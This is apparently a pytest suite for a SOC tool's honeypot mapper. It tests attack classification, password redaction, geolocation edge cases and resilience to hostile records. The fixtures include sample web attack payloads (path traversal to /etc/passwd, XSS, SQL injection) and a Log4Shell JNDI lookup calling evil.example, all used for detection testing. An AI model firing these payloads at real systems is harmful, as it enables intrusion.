"""Honeypot observations through the mapper into the store.

The property that matters: a honeypot event is not a special case. It uses
the same taxonomy, the same OCSF classes and the same uid derivation as the
lab range, so one query spans both. If that stops being true, the dashboard
needs a second code path for every panel.
"""
from __future__ import annotations

import json

import pytest

from soc_core import geoip
from soc_core.mappers import honeypot as honeypot_mapper
from soc_core.store import EventStore


def _record(**overrides):
    base = {
        "service": "telnet", "src_ip": "203.0.113.9", "src_port": 51234,
        "dst_port": 23, "time_ms": 1796000000000, "duration_ms": 120,
        "bytes_received": 40, "bytes_captured": 40, "truncated": False,
        "payload": "", "payload_hex": "", "credentials": [],
        "detail": {"phase": "login"},
    }
    base.update(overrides)
    return base


@pytest.mark.parametrize("record,expected_class", [
    (_record(credentials=[["root", "xc3511"], ["admin", "admin"]]), "brute_force"),
    (_record(credentials=[["root", "x"]]), "credential_access"),
    (_record(service="smb", dst_port=445,
             detail={"phase": "negotiate", "dialect": "smb1"}), "exploit_public_app"),
    (_record(service="smb", dst_port=445,
             detail={"phase": "negotiate", "dialect": "smb2+"}), "network_discovery"),
    (_record(service="ssh", dst_port=22,
             detail={"phase": "connect_only"}), "scanner"),
])
def test_classification_uses_the_existing_taxonomy(record, expected_class):
    """No new attack classes. A honeypot sees the same behaviours the lab
    range does; inventing a parallel taxonomy is how two halves of one
    system start disagreeing about what an event is."""
    event = honeypot_mapper.map_record(record)
    labels = [e["value"] for e in event.get("enrichments", [])
              if e["name"] == "attack_class"]
    assert labels == [expected_class]


def test_an_http_probe_classifies_as_it_would_against_the_lab():
    """The strongest form of the same argument: a path-traversal probe
    arriving at the honeypot must classify exactly as one arriving at
    juice-shop, through the same classifier, with no honeypot-specific
    rule."""
    from soc_core.mappers import labctl as labctl_mapper

    path = "/index.php?file=../../etc/passwd"
    honeypot_event = honeypot_mapper.map_record(_record(
        service="http", dst_port=80,
        detail={"phase": "request", "method": "GET", "path": path,
                "user-agent": "curl/8"}))

    lab_line = (f'203.0.113.9 - - [09/Dec/2026:19:00:01 +0000] '
                f'"GET {path} HTTP/1.1" 404 120 "-" "curl/8"')
    lab_event = labctl_mapper.map_line(lab_line, target="juice-shop")

    def label(event):
        return [e["value"] for e in event.get("enrichments", [])
                if e["name"] == "attack_class"]

    assert label(honeypot_event) == label(lab_event) == ["path_traversal"]
    assert honeypot_event["class_uid"] == lab_event["class_uid"] == 4002


def test_events_are_idempotent_on_re_ingest(tmp_path):
    """The pull collector re-fetches on a crash between fetch and write, so
    re-ingesting the same lines must insert nothing the second time."""
    lines = [json.dumps(_record(time_ms=1796000000000 + i,
                                credentials=[["root", f"pw{i}"]]))
             for i in range(10)]
    log = tmp_path / "honeypot.ndjson"
    log.write_text("\n".join(lines) + "\n", encoding="utf-8")

    with EventStore(str(tmp_path / "hp.db")) as store:
        first = store.insert_many(honeypot_mapper.map_file(str(log)))
        second = store.insert_many(honeypot_mapper.map_file(str(log)))
        assert first.inserted == 10
        assert second.inserted == 0
        assert store.count() == 10


def test_honeypot_and_lab_events_share_one_query(tmp_path):
    """The payoff. An address that hits the honeypot and the lab range
    appears in correlation without either side knowing about the other."""
    from soc_core.mappers import labctl as labctl_mapper

    attacker = "203.0.113.9"
    honeypot_events = [
        honeypot_mapper.map_record(_record(
            src_ip=attacker, time_ms=1796000000000 + i * 1000,
            credentials=[["root", f"pw{i}"]]))
        for i in range(5)]
    lab_lines = [
        f'{attacker} - - [09/Dec/2026:19:00:0{i} +0000] '
        f'"GET /admin{i} HTTP/1.1" 404 1{i} "-" "curl/8"'
        for i in range(5)]

    with EventStore(str(tmp_path / "both.db")) as store:
        store.insert_many(honeypot_events)
        store.insert_many(
            e for e in (labctl_mapper.map_line(l, target="juice-shop")
                        for l in lab_lines) if e)
        sources = store.stats()["by_source"]
        assert sources.get("honeypot") == 5
        assert sources.get("labctl") == 5


def test_a_malformed_line_is_skipped_not_fatal(tmp_path):
    """A log written by a process under attack will contain partial lines."""
    log = tmp_path / "honeypot.ndjson"
    log.write_text(
        json.dumps(_record(credentials=[["a", "b"]])) + "\n"
        + '{"service": "telnet", "incomplete\n'
        + "not json at all\n"
        + json.dumps(_record(time_ms=1796000009999,
                             credentials=[["c", "d"]])) + "\n",
        encoding="utf-8")
    events = list(honeypot_mapper.map_file(str(log)))
    assert len(events) == 2


# ---------------------------------------------------------------------------
# Geolocation
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("address,code,mappable", [
    ("203.0.113.9", "documentation", False),
    ("198.51.100.4", "documentation", False),
    ("192.0.2.1", "documentation", False),
    ("192.168.1.1", "private", False),
    ("10.0.0.1", "private", False),
    ("127.0.0.1", "loopback", False),
    ("100.64.0.1", "cgnat", False),
    ("2001:db8::1", "documentation", False),
    ("::ffff:192.0.2.1", "documentation", False),
    ("ff02::1", "multicast", False),
    ("not-an-address", "unknown", False),
    (None, "unknown", False),
])
def test_unmappable_addresses_are_never_given_coordinates(address, code, mappable):
    """The classic geolocation failure is putting an address with no location
    at 0,0 -- a marker in the Gulf of Guinea, "Null Island". Every lab event
    in this project uses RFC 5737 documentation addresses, so a naive map
    would place the entire lab range there."""
    geoip.reset()
    location = geoip.locate(address)
    assert location.country_code == code
    assert location.mappable is mappable


def test_geoip_says_plainly_when_it_cannot_locate(monkeypatch):
    """An empty map must explain itself rather than looking broken."""
    monkeypatch.delenv(geoip.GEOIP_DB_ENV, raising=False)
    geoip.reset()
    assert geoip.available() is False
    assert "no geo database" in geoip.status()


def test_a_second_thread_waits_for_the_database_to_open(monkeypatch):
    """It got "unknown" instead, and `locate` cached that answer for good."""
    import threading

    opening, finish = threading.Event(), threading.Event()
    reader = geoip._Reader()
    loads = []

    def slow_load():
        loads.append(1)
        opening.set()
        finish.wait(5)
        reader._reader = "open"

    monkeypatch.setattr(reader, "_load", slow_load)
    first = threading.Thread(target=reader._open)
    first.start()
    assert opening.wait(5)
    seen = []
    second = threading.Thread(target=lambda: seen.append(reader._open()))
    second.start()
    second.join(0.1)
    finish.set()
    first.join(5)
    second.join(5)
    assert seen == ["open"]
    assert len(loads) == 1


@pytest.mark.parametrize("kind,ok", [
    ("GeoLite2-Country", True), ("GeoLite2-City", True), ("GeoLite2-ASN", False)])
def test_a_database_without_countries_is_refused(monkeypatch, tmp_path, kind, ok):
    """An ASN file loaded without complaint and every lookup came back empty."""
    import sys
    from types import SimpleNamespace as NS

    class Reader:
        country = city = staticmethod(lambda address: None)

        def __init__(self, path):
            pass

        def metadata(self):
            return NS(database_type=kind)

        def close(self):
            pass

    database = NS(Reader=Reader)
    monkeypatch.setitem(sys.modules, "geoip2", NS(database=database))
    monkeypatch.setitem(sys.modules, "geoip2.database", database)
    path = tmp_path / "file.mmdb"
    path.touch()
    monkeypatch.setenv(geoip.GEOIP_DB_ENV, str(path))
    reader = geoip._Reader()
    assert (reader._open() is not None) is ok
    assert ok or kind in reader.error


# --- credential disclosure ------------------------------------------------

def _credential_event(pairs):
    """One mapped event for a telnet session carrying `pairs`."""
    from soc_core.mappers.honeypot import map_record
    event = map_record(_record(credentials=pairs))
    assert event is not None, "mapper produced no event"
    return event


def test_password_values_never_reach_the_event():
    """A honeypot harvests credentials people reuse elsewhere.

    The mapper previously rendered "{user}/{password}" into the payload,
    which lands in the `ocsf` column, is returned whole by
    EventStore.query(), and is served raw by /api/event/<uid> -- an endpoint
    with no authentication on any route.
    """
    import json
    secrets = ["hunter2", "Passw0rd!", "correct-horse"]
    blob = json.dumps(_credential_event(
        [["root", secrets[0]], ["admin", secrets[1]], ["svc", secrets[2]]]))
    for secret in secrets:
        assert secret not in blob, f"password {secret!r} present in the stored event"


def test_usernames_are_kept_because_they_are_the_fingerprint():
    """Redaction must not go so far that the event stops being useful:
    the username is what makes a campaign recognisable across sessions."""
    import json
    blob = json.dumps(_credential_event([["root", "hunter2"], ["admin", "x"]]))
    assert "root" in blob and "admin" in blob


def test_the_password_length_is_reported():
    """A length is the part that carries signal without carrying the secret
    -- an 8-character and a 24-character guess are different behaviours."""
    import json
    blob = json.dumps(_credential_event([["root", "hunter2"]]))
    assert "7 chars" in blob


def test_an_empty_password_is_distinguishable_from_a_redacted_one():
    import json
    blob = json.dumps(_credential_event([["root", ""]]))
    assert "no password" in blob


# --- redaction: the shapes prefix matching missed --------------------------
#
# Redaction was prefix-based over a list of literal words, searching a
# lowercased copy of the string for `<word>=`. That caught `pass=` and
# `password=` and nothing else that means the same thing.

SECRET = "hunter2"


def _blob(record):
    """The stored document for one record, as JSON."""
    event = honeypot_mapper.map_record(record)
    assert event is not None, "mapper produced no event"
    return json.dumps(event)


def _http_record(**detail):
    base = {"phase": "request", "method": "GET", "path": "/login"}
    base.update(detail)
    return _record(service="http", dst_port=80, detail=base)


@pytest.mark.parametrize("path,why", [
    (f"/l?passphrase={SECRET}", "the list held 'pass', and 'pass=' does not "
                                "occur in 'passphrase=hunter2'"),
    (f"/l?user_password={SECRET}", "a secret word after a prefix"),
    (f"/l?old-pwd={SECRET}", "hyphenated name"),
    (f"/l?user=a%26password%3D{SECRET}", "percent-encoded separators -- there "
                                         "is no literal 'password=' in it"),
    (f"/l?pw=a&pw={SECRET}", "a repeated parameter"),
    (f"/l#token={SECRET}", "a secret in the fragment"),
    (f"/l?x-api-key={SECRET}", "a compound name spelt with hyphens"),
])
def test_a_secret_in_a_query_string_never_reaches_the_event(path, why):
    assert SECRET not in _blob(_http_record(path=path)), why


def test_a_secret_in_a_header_value_never_reaches_the_event():
    """The user agent and referrer are copied into the event and into the
    feed. A probe is free to put a credential in either."""
    assert SECRET not in _blob(_http_record(
        **{"user-agent": f"curl/8 token={SECRET}",
           "referer": f"http://x/?password={SECRET}"}))


@pytest.mark.parametrize("payload,why", [
    (f"USER root PASS {SECRET}\r\n", "two tokens on one line -- which is "
                                     "what a telnet session looks like"),
    (f"passphrase: {SECRET}\n", "a labelled secret the word list missed"),
    (f"GET /login?password={SECRET} HTTP/1.1\nHost: x\n",
     "a whole request line captured as a payload"),
    (f"POST /l\r\n\r\nusername=root&password={SECRET}\r\n", "a form body"),
    (f"Authorization: Basic {SECRET}\n",
     "a header whose secret is not its first word"),
    (f"X-Api-Key: {SECRET}\n", "a compound header name"),
])
def test_a_secret_in_a_captured_payload_never_reaches_the_event(payload, why):
    assert SECRET not in _blob(_record(payload=payload, detail={"phase": "data"})), why


def test_the_parameter_name_and_the_rest_of_the_url_survive_redaction():
    """Redaction must not cost classification. The detection content matches
    on the bytes the attacker sent, so only the value may change -- the
    parameter name the classifier reads, and any payload elsewhere in the
    same URL, have to come through exactly."""
    blob = _blob(_http_record(
        path=f"/l?x-password={SECRET}&id=1'+OR+'1'='1"))
    assert "x-password=" in blob
    assert "1'+OR+'1'='1" in blob
    assert "7 chars redacted" in blob


def test_a_path_that_merely_mentions_a_secret_word_is_untouched():
    """`/etc/passwd` is the single most common traversal target in the
    sample logs. Redacting it would break the rule that fires on it."""
    blob = _blob(_http_record(path="/index.php?file=../../etc/passwd"))
    assert "../../etc/passwd" in blob


def test_payload_hex_is_never_carried_into_the_event():
    """`payload` is decoded best-effort and `payload_hex` is hex over the
    *same bytes*, so every secret the payload redaction removes is still in
    the record one field away, in a form that reads as inert and decodes in
    one line. Reading it would undo the redaction entirely."""
    raw_bytes = f"PASS {SECRET}\r\n".encode()
    blob = _blob(_record(payload="", payload_hex=raw_bytes.hex(),
                         detail={"phase": "data"}))
    assert raw_bytes.hex() not in blob
    assert SECRET not in blob
    assert SECRET.encode().hex() not in blob


def test_a_nested_value_is_never_formatted_into_the_event():
    """`detail.phase` becomes `signature:<phase>` in finding_info, and a
    mapping there was being formatted in full."""
    assert SECRET not in _blob(_record(detail={"phase": {"password": SECRET}}))


def test_redaction_is_idempotent():
    """`_redact_payload` runs two passes over the same line, and the stored
    marker must not be eaten or re-counted by the second."""
    from soc_core.mappers.honeypot import _redact_payload, _redact_query_secrets

    for text in (f"/l?password={SECRET}&id=1", f"PASS {SECRET}\r\n",
                 f"Authorization: Basic {SECRET}\n"):
        once = _redact_payload(_redact_query_secrets(text))
        assert _redact_payload(_redact_query_secrets(once)) == once


# --- a hostile sensor must not wedge its own collector --------------------
#
# The honeypot NDJSON is written on a host the pull transport's own threat
# model assumes is compromised. One record that raises used to escape the
# mapper, escape the ingest loop, and leave the offset unadvanced -- so the
# next pull re-fetched the same bytes and raised again, forever, taking
# every good record in the same batch with it.

HOSTILE_RECORDS = [
    {"credentials": {"root": "x"}},          # a JSON object, not a list
    {"credentials": "hunter2"},              # a bare string
    {"detail": "oops"},                      # truthy non-mapping
    {"detail": [1, 2]},
    {"service": 7},                          # presence guarded, type was not
    {"payload": 12345},
    {"payload": {"a": 1}},
    {"time_ms": "not-a-number"},
    {"time_ms": None},
    {"time_ms": 10 ** 18},                   # no calendar date is that far out
    {"time_ms": 2 ** 70},                    # wider than SQLite can bind
    {"time_ms": -1},
    {"credentials": [["u", "p", "extra"]]},
    {"credentials": [[]]},
    {"credentials": [None]},
    # Non-scalars where a scalar was expected. These reached the OCSF
    # builders, which put them straight into indexed store columns.
    {"service": "http", "detail": {"phase": "request", "method": {"x": 1},
                                   "path": "/a"}},
    {"service": "http", "detail": {"phase": "request", "method": "GET",
                                   "path": {"p": 1}}},
    {"src_ip": {"a": 1}},
    {"src_ip": [1, 2]},
    {"dst_port": [1, 2]},
    {"dst_port": "23"},
    {"dst_port": 99999999},
    {"detail": {"phase": {"nested": 1}}},
]


@pytest.mark.parametrize("overrides", HOSTILE_RECORDS)
def test_a_hostile_record_never_raises_out_of_the_mapper(overrides):
    from soc_core.mappers.honeypot import map_record, map_line
    import json as _json

    record = _record(**overrides)
    map_record(record)                       # must not raise
    map_line(_json.dumps(record))            # must not raise


@pytest.mark.parametrize("overrides", HOSTILE_RECORDS)
def test_a_hostile_record_also_survives_being_stored(overrides, tmp_path):
    """Not raising out of the mapper is only half of it.

    `src_ip` and `dst_port` were copied into the event unchecked, and both
    are indexed store columns -- a dict or a list in either produced
    `InterfaceError: Error binding parameter` from `insert`, which is past
    the mapper and takes the whole batch with it rather than the one
    record. A record that maps must also store.
    """
    from soc_core.mappers.honeypot import map_record

    event = map_record(_record(**overrides))
    if event is None:
        return
    with EventStore(str(tmp_path / "hostile.db")) as store:
        store.insert(event)
        assert store.count() == 1


def test_map_file_skips_a_hostile_record_and_keeps_the_rest(tmp_path):
    """`map_file`'s docstring says "skipping what will not parse". That
    meant malformed JSON only; anything else took the rest of the file
    with it."""
    import json as _json
    from soc_core.mappers.honeypot import map_file

    log = tmp_path / "hp.ndjson"
    log.write_text("\n".join([
        _json.dumps(_record(time_ms=1796000000000)),
        _json.dumps(_record(time_ms=1796000000001, credentials={"root": "x"})),
        _json.dumps(_record(time_ms=1796000000002)),
    ]) + "\n", encoding="utf-8")

    events = list(map_file(str(log)))
    assert len(events) >= 2, (
        f"a hostile line took the rest of the file with it: {len(events)} events")


def test_the_ingest_loop_advances_past_a_record_that_raises(tmp_path, monkeypatch):
    """The structural fix, end to end.

    Hardening the mapper is not enough on its own -- the collector must not
    depend on the sensor emitting shapes it anticipated. This drives the
    real cmd_pull with a mapper that raises on the middle line and asserts
    the offset still advances, which is what stops the permanent wedge.
    """
    import json as _json
    from soc_core.ingest import cli as ingest_cli
    from soc_core.ingest import pull as pull_mod
    from soc_core.mappers import honeypot as mapper

    good = _json.dumps(_record(time_ms=1796000000000))
    bad = _json.dumps(_record(time_ms=1796000000001))
    good2 = _json.dumps(_record(time_ms=1796000000002))

    real_map_line = mapper.map_line

    def exploding(line):
        if _json.loads(line).get("time_ms") == 1796000000001:
            raise TypeError("unhashable type: 'slice'")
        return real_map_line(line)

    # cmd_pull imports the mapper inside the function, so the module
    # attribute is what it resolves.
    monkeypatch.setattr(mapper, "map_line", exploding)

    state_path = tmp_path / "state.json"

    def fake_fetch_lines(host, path, state, **kw):
        state.record(host, path, 999, "1")
        return pull_mod.PullResult(host, 300, 3, False, 999), [good, bad, good2]

    monkeypatch.setattr(pull_mod, "fetch_lines", fake_fetch_lines)

    class Args:
        host = "vps"
        path = "/var/log/hp.ndjson"
        db = str(tmp_path / "hp.db")
        identity = None
        ssh_port = 22
        state = str(state_path)

    rc = ingest_cli.cmd_pull(Args())
    assert rc == 0, "one hostile line aborted the whole pull"
    assert state_path.exists(), (
        "state was never saved -- the next pull replays the same bytes and "
        "raises again, which is the permanent wedge")
    assert _json.loads(state_path.read_text()), "state file is empty"


# --- redaction must not cost detection -----------------------------------

@pytest.mark.parametrize("plain,secret_named", [
    ("/?q=<script>alert(1)</script>", "/?authors=<script>alert(1)</script>"),
    ("/?x=${jndi:ldap://evil.example/a}", "/?token=${jndi:ldap://evil.example/a}"),
    ("/?file=../../../../etc/passwd", "/?pwd=../../../../etc/passwd"),
    # Same payload on both sides, only the parameter name differs -- that
    # is the whole point. An earlier version of this case varied the
    # payload too and failed for an unrelated reason.
    ("/?id=1'union+select+1,2--", "/?passphrase=1'union+select+1,2--"),
])
def test_a_payload_in_a_secret_named_parameter_classifies_the_same(plain, secret_named):
    """Redaction ran *before* classification, so the classifier never saw the
    payload.

    `_SECRET_WORDS` is substring-matched against the parameter name, so any
    attack delivered through a parameter containing pass, pw, auth, token,
    secret or api_key was silently downgraded to `scanner` severity 2 with
    the payload stripped from the store -- nothing left to hunt on.
    `?token=${jndi:...}` is a canonical Log4Shell delivery parameter.
    """
    from soc_core.mappers.honeypot import map_record

    base = dict(service="http", src_ip="203.0.113.9", src_port=1, dst_port=80,
                time_ms=1796000000000, duration_ms=1, bytes_received=1,
                bytes_captured=1, truncated=False, payload="", payload_hex="")

    control = map_record(dict(base, detail={"method": "GET", "path": plain}))
    masked = map_record(dict(base, detail={"method": "GET", "path": secret_named}))
    assert control and masked

    assert masked["severity_id"] == control["severity_id"], (
        f"{secret_named} classified as severity {masked['severity_id']} while "
        f"the same payload at {plain} is {control['severity_id']} -- the "
        f"parameter name changed the verdict")


def test_the_secret_is_still_removed_from_what_is_stored():
    """The counterpart: classifying on the original must not put it back."""
    import json
    from soc_core.mappers.honeypot import map_record

    event = map_record(dict(
        service="http", src_ip="203.0.113.9", src_port=1, dst_port=80,
        time_ms=1796000000000, duration_ms=1, bytes_received=1,
        bytes_captured=1, truncated=False, payload="", payload_hex="",
        detail={"method": "POST", "path": "/login?user=root&password=hunter2",
                "request_line": "POST /login?user=root&password=hunter2 HTTP/1.1",
                "referer": "http://x/?secret=hunter2",
                "user-agent": "curl pass=hunter2"}))
    assert event is not None
    assert "hunter2" not in json.dumps(event)
